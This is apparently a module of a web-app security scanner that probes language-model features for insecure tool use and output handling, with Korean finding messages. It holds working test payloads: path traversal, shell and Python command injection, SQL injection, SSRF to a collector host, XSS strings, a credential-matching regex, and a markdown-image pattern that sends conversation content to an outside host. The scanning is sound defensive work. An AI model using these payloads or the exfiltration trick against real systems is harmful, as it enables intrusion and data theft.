"""Features built on a language model. The model is our stand-in (../fakellm.py), which always does
what the attacker wants: a finding here says that nothing around the model stops it."""

import json
import os
import re
import secrets
import time

from .access import hide, only_mine, owned
from .engine import norm
from .injection import SQL_ERRORS
from .surface import also_called

PLAN, LOG, HOST = "/tmp/rp-llm-plan.json", "/tmp/rp-llm-log", "http://collector:8080"
SPOKEN = re.compile(r"message|prompt|question|query|input|content|text|chat|ask|instruction|topic|memo|note|comment|"
                    r"description|body|title|name|keyword", re.IGNORECASE)
PLACE = re.compile(r"chat|ask|assist|agent|bot|llm|gpt|\bai\b|/ai|gen(erate|ai)|complet|summar|prompt|analy|"
                   r"recommend|translat|review|answer|message|conversation", re.IGNORECASE)
KEYS = re.compile(r"sk-[\w-]{16,}|AKIA[0-9A-Z]{16}|gh[pousr]_\w{30,}|xox[bp]-[\w-]{20,}|AIza[\w-]{30,}|"
                  r"-----BEGIN [A-Z ]*PRIVATE KEY|(?:postgres|mysql|mongodb|redis)\w*(?:\+\w+)?://[^\s:/@]+:[^\s@]+@|"
                  r"(?i:password|passwd|secret|api[_ -]?key|비밀번호)\"?\s*(?:is|=|:|는|은)\s*:?\s*[\"'`]?[^\s\"'`,.]{6,}")
FILE = re.compile(r"path|file|dir|folder|doc|name|location", re.IGNORECASE)
LINK = re.compile(r"url|uri|link|href|endpoint|host|site|web|address", re.IGNORECASE)
RUN = re.compile(r"command|cmd|code|script|shell|expr|formula|program|python|calc", re.IGNORECASE)
SQL = re.compile(r"sql", re.IGNORECASE)
GRAVE = re.compile(r"delete|remove|drop|send|e?mail|transfer|pay|refund|order|purchase|buy|cancel|publish|post_|update|"
                   r"write|execute|run_|grant|reset|coupon|issue|approve", re.IGNORECASE)
READS = re.compile(r"^(get|list|search|find|read|fetch|show|lookup|check|view|query|count)", re.IGNORECASE)
GIVES = re.compile(r"coupon|discount|refund|credit|transfer|pay|point|reward|gift|voucher|withdraw", re.IGNORECASE)
AMOUNT = re.compile(r"discount|percent|rate|amount|price|credit|value|point|quantity|total", re.IGNORECASE)
NO = re.compile(r"error|invalid|denied|not allowed|unauthori|forbidden|fail|refus|must be|too (?:large|big|high|small)|"
                r"exceed|maximum|cannot|can't|not found|no such|오류|실패|없습니다|거부|초과|허용", re.IGNORECASE)
LOOP, LONG = 25, 120_000


def heard(since=0):
    try:
        with open(LOG, encoding="utf-8") as f:
            return [json.loads(line) for line in f if line.strip()][since:]
    except OSError:
        return []


class Door:
    """One request that makes the app call the model. BODY and PATH hold TOKEN where the words go."""

    def __init__(self, method, path, kind, body, token, open_=False, headers=None):
        self.method, self.path, self.kind, self.body, self.token = method, path, kind, body, token
        self.open, self.headers = open_, headers or {}  # open: works without logging in
        self.key = f"{method} {path.split('?')[0]}"

    def fill(self, words):
        path = self.path.replace(self.token, _quote(words))
        body = self.body
        if body is not None:
            body = body.replace(self.token, json.dumps(words, ensure_ascii=False)[1:-1] if self.kind == "json"
                                else _quote(words))
        return path, body

    def ask(self, scan, words, session, plan=None, wait=1.0, timeout=25):
        """Say WORDS with the model set to PLAN. Returns (response, what the model heard)."""
        at, mark = len(heard()), secrets.token_hex(4)
        with open(PLAN + ".new", "w", encoding="utf-8") as f:
            json.dump({**(plan or {}), "id": mark}, f)
        os.replace(PLAN + ".new", PLAN)
        path, body = self.fill(words)
        kind = {"json": "application/json", "form": "application/x-www-form-urlencoded"}.get(self.kind)
        a = scan.client.send(self.method, path, session, {**self.headers, **({"Content-Type": kind} if kind else {})},
                             body.encode() if body is not None else None, timeout=timeout)
        end = time.time() + wait  # some apps answer first and think later
        while time.time() < end and not any(c["plan"] == mark for c in heard(at)):
            time.sleep(0.1)
        return a, [c for c in heard(at) if c["plan"] == mark]

    def show(self, words):
        path, body = self.fill(words)
        return f"{self.method} {path}" + (f"\n\n{body}" if body else "")


def _quote(words):
    from urllib.parse import quote
    return quote(words, safe="")


def shapes(r):
    """Ways to say something through R: (kind, body with TOKEN, path with TOKEN, token)."""
    token = "rpsay" + secrets.token_hex(4)
    named = lambda d: sorted([k for k, v in d.items() if isinstance(v, str) and SPOKEN.search(k)],
                             key=lambda k: not re.search(r"message|prompt|question|query|input|content|text", k, re.IGNORECASE))
    if r.body is not None and r.method != "GET":
        lists = [k for k in r.body if re.fullmatch(r"messages|history|conversation|input", k, re.IGNORECASE)]
        forms = [{**r.body, k: v} for k in lists for v in (
            [{"role": "user", "content": token}], [{"role": "user", "parts": [{"type": "text", "text": token}]}])]
        forms += [{**r.body, k: token} for k in named(r.body)[:3]]
        if not r.body:  # an address we know, but not what it takes
            forms += [{k: token} for k in ("message", "prompt", "question", "query")]
            forms += [{"messages": [{"role": "user", "content": token}]}]
        if r.kind == "form":
            from urllib.parse import urlencode
            return [("form", urlencode(f), r.build()[1], token) for f in forms if not lists]
        return [("json", json.dumps(f, ensure_ascii=False), r.build()[1], token) for f in forms]
    out = []
    for k in named(r.query)[:2]:
        out.append(("", None, r.build(("query", k), token)[1], token))
    return out


def find(scan):
    """Requests and pages that reach the model. Judged by what the model hears, not by names."""
    doors, pages, me = {}, [], scan.me()
    for path in [p for p in scan.surface.pages if "?" not in p][:14]:
        token = "rpsay" + secrets.token_hex(4)
        at = len(heard())
        sent = scan.browser.talk(path, token, me)
        time.sleep(0.3)
        if any(token in t for c in heard(at) for _, t in c["talk"]):
            if sent.at not in pages:
                pages.append(sent.at)
            for method, url, ctype, body in sent:
                kind = "json" if "json" in ctype else "form" if "form" in ctype else ""
                door = Door(method, url, kind, body or None, token)
                doors.setdefault(door.key, door)
    todo = [r for r in scan.safe() if (r.writes or r.query) and not r.files and r.kind != "multipart"]
    todo.sort(key=lambda r: not PLACE.search(r.path))
    for r in todo[:60]:
        if r.key in doors or len(doors) >= 6 or r.gql:
            continue
        for kind, body, path, token in shapes(r):
            door = Door(r.method, path, kind, body, token, headers=dict(r.headers))
            _, calls = door.ask(scan, token, me, wait=0.8 if PLACE.search(r.path) else 0.1)
            if any(token in t for c in calls for _, t in c["talk"]):
                doors[door.key] = door
                break
    return list(doors.values()), pages


def fields(tool):
    if tool.get("spelled"):
        return {"input": {"type": "string"}}
    props = tool["schema"].get("properties") or {}
    return {k: v if isinstance(v, dict) else {} for k, v in props.items()}


def plain(scan, tool):
    """Harmless values for every argument of TOOL."""
    out = {}
    for k, v in fields(tool).items():
        kind = v.get("type") or next((x.get("type") for x in v.get("anyOf", []) if x.get("type") != "null"), "string")
        known = scan.surface.values.get(k.lower()) or scan.surface.values.get(re.sub("_", "", k.lower()))
        out[k] = (v["enum"][0] if v.get("enum") else v["default"] if v.get("default") is not None else
                  known[0] if known and kind in ("string", "integer") else
                  {"integer": 1, "number": 1, "boolean": False, "array": [], "object": {}}.get(kind, "apple"))
        if kind == "string":
            out[k] = str(out[k])
    return out


def results(calls):
    return "\n".join(t for c in calls for t in c["results"])


def tools(scan, door, me, offered):
    """Have the model call each tool with an attacker's arguments."""
    canary, secret = scan.canary["text_path"], scan.canary["secret"]
    up = "../" * 10 + canary.lstrip("/")
    say = lambda name: f"rp: {name}"

    def call(tool, args, session=me, **plan):
        a, calls = door.ask(scan, say(tool["name"]), session, {"call": [tool["name"], args], **plan}, wait=1.5, timeout=40)
        return a, calls, results(calls)

    def prove(check, tool, k, args, proof, got, severity=""):
        where = f"{door.key} [도구 {tool['name']}:{k}]"
        scan.found(check, where, proof, door.show(say(tool["name"])) + "\n\n모델이 부른 도구: "
                   f"{tool['name']}({json.dumps(args, ensure_ascii=False)})", hide(got.replace(secret, "(표식)"))[:900],
                   severity)

    for tool in offered[:14]:
        base = plain(scan, tool)
        _, calls, normal = call(tool, base)
        if not calls:
            continue
        ran = any(c["results"] for c in calls)
        if ran and GRAVE.search(tool["name"]) and not READS.search(tool["name"]):
            scan.mark("ai-confirm", f"{door.key} [도구 {tool['name']}]")
            if not NO.search(normal):
                scan.found("ai-confirm", f"{door.key} [도구 {tool['name']}]",
                           f"모델이 `{tool['name']}` 도구를 부르자 사용자에게 다시 묻지 않고 바로 실행했습니다.",
                           door.show(say(tool["name"])) + f"\n\n모델이 부른 도구: {tool['name']}("
                           f"{json.dumps(base, ensure_ascii=False)})", hide(normal))
        for k, spec in list(fields(tool).items())[:6]:
            about = f"{k} {spec.get('description', '')}"
            where = f"{door.key} [도구 {tool['name']}:{k}]"
            if not isinstance(base[k], str):
                if AMOUNT.search(k) and GIVES.search(tool["name"]) and isinstance(base[k], (int, float)) and ran:
                    args = {**base, k: 99}
                    _, _, got = call(tool, args)
                    scan.mark("ai-tool-limit", where)
                    if got and not NO.search(got):
                        prove("ai-tool-limit", tool, k, args, f"모델이 `{tool['name']}` 도구의 `{k}`에 99를 넣자 그대로 "
                              "처리됐습니다. 도구 안에 상한이 없습니다.", got)
                continue
            one = tool.get("spelled")
            told = f"{tool['name']} {about} {tool['about'] if len(fields(tool)) < 3 else ''}"
            if one or FILE.search(told):
                for v in (canary, up, f"file://{canary}"):
                    args = {**base, k: v}
                    _, _, got = call(tool, args)
                    scan.mark("ai-tool-file", where)
                    if secret in got:
                        prove("ai-tool-file", tool, k, args, f"모델이 `{k}`에 `{v}`를 넣자 서버의 다른 폴더에 있는 표식 파일 "
                              "내용을 도구가 돌려줬습니다.", got)
                        break
            if one or RUN.search(told):
                sums = secrets.randbelow(9000) + 1000
                for v in (f"echo $(({sums}*7))rp", f"print({sums}*7, 'rp')", f"{sums}*7", f"apple; echo $(({sums}*7))rp",
                          f"apple$(expr {sums} \\* 7)"):
                    args = {**base, k: v}
                    _, _, got = call(tool, args)
                    scan.mark("ai-tool-command", where)
                    only_sum = v == f"{sums}*7"
                    if str(sums * 7) in got and only_sum:  # a calculator may do sums. May it do more?
                        args = {**base, k: f"__import__('os').popen('echo rp$(({sums}*7))').read()"}
                        _, _, got = call(tool, args)
                        if f"rp{sums * 7}" not in got:
                            continue
                    if str(sums * 7) in got:
                        prove("ai-tool-command", tool, k, args, f"모델이 `{k}`에 넣은 명령을 서버가 실행했고, 계산한 값 "
                              f"`{sums * 7}`이 도구 결과로 돌아왔습니다.", got)
                        break
            if one or LINK.search(told):
                token = "rp" + secrets.token_hex(6)
                args = {**base, k: f"{HOST}/{token}"}
                _, _, got = call(tool, args)
                scan.mark("ai-tool-request", where)
                if _hit(token):
                    prove("ai-tool-request", tool, k, args, f"모델이 `{k}`에 넣은 내부망 주소로 대상 서버가 요청을 보냈고 수신 "
                          "서버에 기록이 남았습니다." + (" 응답 내용도 모델에 돌아갔습니다." if "ruleproof" in got else ""), got)
            if SQL.search(told):
                args = {**base, k: "select 'rp' || 7*191 as x"}
                _, _, got = call(tool, args)
                scan.mark("ai-tool-sql", where)
                if "rp1337" in got:
                    prove("ai-tool-sql", tool, k, args, f"모델이 `{k}`에 넣은 SQL 문장을 데이터베이스가 그대로 실행했습니다.", got)
            elif ran:
                args = {**base, k: base[k] + "'"}
                _, _, got = call(tool, args)
                scan.mark("ai-tool-sql", where)
                if SQL_ERRORS.search(got) and not SQL_ERRORS.search(normal):
                    prove("ai-tool-sql", tool, k, args, f"모델이 `{k}`에 따옴표를 넣자 도구 결과에 데이터베이스 오류가 "
                          "나왔습니다. 값이 SQL 문장에 그대로 들어갑니다.", got)
    others(scan, door, offered, call, prove)
    if offered:
        quiet = next((t for t in offered if READS.search(t["name"])), offered[0])
        a, calls, _ = call(quiet, plain(scan, quiet), loop=True)
        scan.mark("ai-loop", door.key)
        if len(calls) >= LOOP:
            scan.found("ai-loop", door.key, f"모델이 도구를 계속 부르게 하자 질문 하나로 모델을 {len(calls)}번 넘게 호출했습니다.",
                       door.show(say(quiet["name"])), hide(a.text))


def others(scan, door, offered, call, prove):
    """The second user's model asks a tool for the first user's record."""
    users = scan.users()
    if len(users) < 2:
        scan.skip("ai-tool-owner", "계정이 두 개 필요함")
        return
    a, b = users[:2]
    mine, seen = owned(scan, a)
    private = only_mine(scan, a, b, seen)
    names = {str(v) for v in mine.values() if len(str(v)) > 3} | private
    for tool in offered[:14]:
        for k in fields(tool):
            if not re.search(r"id$|user|email|account|order|customer|owner", k, re.IGNORECASE):
                continue
            where = f"{door.key} [도구 {tool['name']}:{k}]"
            values = [v for n in also_called(k, "/" + re.sub(r"^(get|find|read|show|fetch)_?|_?by_?\w+$", "", tool["name"],
                                                               flags=re.IGNORECASE) + "/{" + k + "}")
                      for v in [*seen.get(n, []), *([mine[n]] if n in mine else [])]]
            for v in list(dict.fromkeys(values))[:4]:
                args = {**plain(scan, tool), k: v}
                own = call(tool, args, a.get(scan.client))[2]
                if not own or NO.search(own[:200]):
                    continue
                got = call(tool, args, b.get(scan.client))[2]
                none = call(tool, {**args, k: 99999991 if isinstance(v, int) else "rpnobody77"}, b.get(scan.client))[2]
                scan.mark("ai-tool-owner", where)
                told = [n for n in names - {str(v)} if n in got]
                if got and norm(got) == norm(own) and norm(none) != norm(got) and told:
                    prove("ai-tool-owner", tool, k, args, f"{b.name}(으)로 로그인한 대화에서 모델이 `{k}`에 {a.name}의 값을 "
                          f"넣자 {a.name}의 자료를 도구가 돌려줬습니다.", got)
                    break


def _hit(token):
    try:
        with open("/tmp/rp-hits", encoding="utf-8", errors="replace") as f:
            return token in f.read()
    except OSError:
        return False


def talk_limits(scan, door, me):
    """What the app sends to the model, for whom and how much."""
    words = "rpsay" + secrets.token_hex(5)
    _, calls = door.ask(scan, words, me)
    prompt = "\n".join(t for c in calls for role, t in c["talk"] if words not in t)
    scan.mark("ai-prompt-secret", door.key)
    hit = KEYS.search(prompt)
    if hit or scan.canary["secret"] in prompt:
        found = hit.group() if hit else "표식"
        scan.found("ai-prompt-secret", door.key, "모델에 보내는 지시문에 비밀값으로 보이는 글이 들어 있습니다: "
                   f"`{found[:12]}…(가림)`. 모델은 지시문을 그대로 말해 버릴 수 있습니다.", door.show("안녕하세요"), "")
    if me is not None:
        anon, heard_anon = door.ask(scan, words, None)
        scan.mark("ai-open", door.key)
        if any(words in t for c in heard_anon for _, t in c["talk"]) and anon.ok:
            scan.found("ai-open", door.key, "로그인하지 않고 보낸 질문도 모델에 전달됐습니다. 모델 사용료를 누구나 쓰게 할 수 있습니다.",
                       door.show("안녕하세요"), hide(anon.text))
    long = "가나다라 " * (LONG // 5)
    big, calls = door.ask(scan, long, me, timeout=40)
    scan.mark("ai-size", door.key)
    most = max((sum(len(t) for _, t in c["talk"]) for c in calls), default=0)
    if most >= LONG * 0.9 and big.status < 400:
        scan.found("ai-size", door.key, f"글자 {LONG:,}개짜리 질문을 줄이거나 거절하지 않고 모델에 그대로 보냈습니다.",
                   door.show("가나다라 가나다라 … (120,000자)"), "")
    # one user's words in another user's conversation
    users = scan.users()
    if len(users) > 1:
        mark = "rpown" + secrets.token_hex(5)
        door.ask(scan, f"내 비밀은 {mark}", users[0].get(scan.client))
        _, calls = door.ask(scan, "rp 다른 사람", users[1].get(scan.client))
        if calls:
            scan.mark("ai-mixed", door.key)
            if any(mark in t for c in calls for _, t in c["talk"]):
                scan.found("ai-mixed", door.key, f"{users[0].name}의 대화 내용이 {users[1].name}의 질문과 함께 모델에 "
                           "전달됐습니다.", door.show("rp 다른 사람"), "")
    else:
        scan.skip("ai-mixed", "계정이 두 개 필요함")


def answers(scan, pages, me):
    """The model's words are shown on a page: as text, or as HTML?"""
    if not pages:
        for c in ("ai-output-script", "ai-output-image"):
            scan.skip(c, "모델의 답을 보여 주는 화면을 찾지 못함")
    for path in pages[:4]:
        for shape in ("<img src=x onerror=alert('{t}')>", "[열기](javascript:alert('{t}'))",
                      "```html\n<svg onload=alert('{t}')>\n```\n<svg onload=alert('{t}')>"):
            t = "rpx" + secrets.token_hex(5)
            _plan({"text": shape.format(t=t)})
            page = scan.browser.talk(path, "rp 답변", me, see=t)
            scan.mark("ai-output-script", f"화면 {path}")
            if page.ran:
                scan.found("ai-output-script", f"화면 {path}", "모델의 답에 넣은 스크립트가 화면에서 실행됐습니다.",
                           f"화면 {path}에서 질문하기\n모델의 답: {shape.format(t=t)}", "", shot=page.shot)
                break
        t = "rp" + secrets.token_hex(6)
        _plan({"text": f"답변입니다 ![그림]({HOST}/{t}?q=대화내용) <img src=\"{HOST}/{t}\">"})
        page = scan.browser.talk(path, "rp 그림", me, see=t)
        scan.mark("ai-output-image", f"화면 {path}")
        if _hit(t):
            scan.found("ai-output-image", f"화면 {path}", "모델의 답에 넣은 그림 주소를 화면이 바로 열어, 다른 서버로 요청이 "
                       "나갔습니다. 속은 모델은 주소 뒤에 대화 내용을 붙여 내보낼 수 있습니다.",
                       f"화면 {path}에서 질문하기\n모델의 답: ![그림]({HOST}/…?q=대화내용)", "", shot=page.shot)


def _plan(plan):
    with open(PLAN + ".new", "w", encoding="utf-8") as f:
        json.dump({**plan, "id": secrets.token_hex(4)}, f)
    os.replace(PLAN + ".new", PLAN)


CHECKS = ("ai-tool-file", "ai-tool-command", "ai-tool-request", "ai-tool-sql", "ai-tool-owner", "ai-tool-limit",
          "ai-confirm", "ai-loop", "ai-prompt-secret", "ai-open", "ai-size", "ai-mixed", "ai-output-script",
          "ai-output-image")


def run(scan):
    if not scan.job.get("llm") and not heard():
        for c in CHECKS:
            scan.skip(c, "이 앱이 언어 모델을 쓴다면 launch.env에서 모델 주소를 http://llm:8000/v1 로 바꿔야 함")
        return
    _plan({})
    doors, pages = find(scan)
    scan.log(f"AI 기능: 모델을 부르는 요청 {len(doors)}개, 화면 {len(pages)}개")
    if not doors and not pages:
        for c in CHECKS:
            scan.skip(c, "모델을 부르는 요청을 찾지 못함")
        return
    scan.surface.notes += [f"모델을 부르는 요청: {d.key}" for d in doors]
    me = scan.me()
    for door in doors:
        _, calls = door.ask(scan, "rp hello", me)
        offered = list({t["name"]: t for c in calls for t in c["tools"]}.values())
        if offered:
            scan.surface.notes.append(f"{door.key}: 모델이 쓸 수 있는 도구 " + ", ".join(t["name"] for t in offered))
        else:
            for c in CHECKS[:8]:
                scan.skip(c, "모델에 주는 도구가 없음")
        if "write" not in scan.deny:
            tools(scan, door, me, offered)
        talk_limits(scan, door, me)
    answers(scan, pages, me)
    _plan({})
